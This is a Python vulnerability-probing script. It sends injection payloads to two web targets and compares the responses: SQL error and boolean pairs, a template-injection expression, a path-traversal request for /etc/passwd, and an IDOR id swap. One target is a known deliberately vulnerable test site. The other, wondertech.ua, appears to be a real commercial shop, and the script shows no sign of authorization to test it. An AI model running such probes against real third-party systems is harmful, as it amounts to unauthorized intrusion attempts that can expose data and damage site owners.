#!/usr/bin/env python3
"""Refined class probes: baseline/exploit delta, boolean pair, sink extraction.

The first pass used substring counts over the whole body; "49" occurs in normal
prices, so SSTI looked positive. This pass compares the parameter's own sink
region and a true/false boolean pair, which is the only honest signal.
"""
import json
import re
import time

from curl_cffi import requests as creq

NO_CACHE = {"Cache-Control": "no-cache, no-store, max-age=0", "Pragma": "no-cache"}

ERR = [
    "Incorrect syntax near", "Unclosed quotation mark", "System.Data.SqlClient",
    "SqlException", "Microsoft OLE DB", "Server Error in '/' Application",
    "You have an error in your SQL syntax", "Warning: mysql", "ORA-0",
]

ASP = "http://testaspnet.vulnweb.com/ReadNews.aspx?id="
WT = ("https://wondertech.ua/cables?extra_fields_sl%5Bexport_43%5D%5Bmin%5D=")


def get(url):
    r = creq.get(url, impersonate="chrome", timeout=30, allow_redirects=True, headers=NO_CACHE)
    return r.status_code, (r.text or "")


def sink(body, needle, width=150):
    i = body.find(needle)
    if i < 0:
        return None
    s = max(0, i - 70)
    return " ".join(body[s:i + width].split())[:220]


def errs(body):
    return {e: body.count(e) for e in ERR if e in body}


def pair(name, base_url, expl_url, needle):
    sb, bb = get(base_url)
    time.sleep(0.4)
    se, be = get(expl_url)
    time.sleep(0.4)
    return {
        "probe": name,
        "baseline": {"status": sb, "bytes": len(bb.encode()), "sink": sink(bb, needle)},
        "exploit": {"status": se, "bytes": len(be.encode()), "sink": sink(be, needle),
                    "errors": errs(be)},
        "delta": len(be.encode()) - len(bb.encode()),
        "baseline_errors": errs(bb),
    }


def main():
    res = {}

    res["asp-idor-1-2"] = pair("idor", ASP + "1", ASP + "2", "ReadNews")
    res["asp-sqli-quote"] = pair("sqli-error", ASP + "1", ASP + "1%27", "ReadNews")
    res["asp-bool-true"] = pair("sqli-bool", ASP + "1", ASP + "1%20AND%201%3D1", "ReadNews")
    res["asp-bool-false"] = pair("sqli-bool", ASP + "1%20AND%201%3D1", ASP + "1%20AND%201%3D2",
                                "ReadNews")
    res["wt-sqli-quote"] = pair("sqli", WT + "11/2011", WT + "11/2011%27", '[min]')
    res["wt-ssti"] = pair("ssti", WT + "11/2011", WT + "%24%7B7*7%7D", '[min]')
    res["wt-lfi"] = pair("lfi", WT + "11/2011", WT + "..%2F..%2F..%2F..%2Fetc%2Fpasswd", '[min]')

    print(json.dumps(res, ensure_ascii=False, indent=1))
    with open("/root/evidence/class_probes2.json", "w", encoding="utf-8") as f:
        json.dump(res, f, ensure_ascii=False, indent=1)


if __name__ == "__main__":
    main()
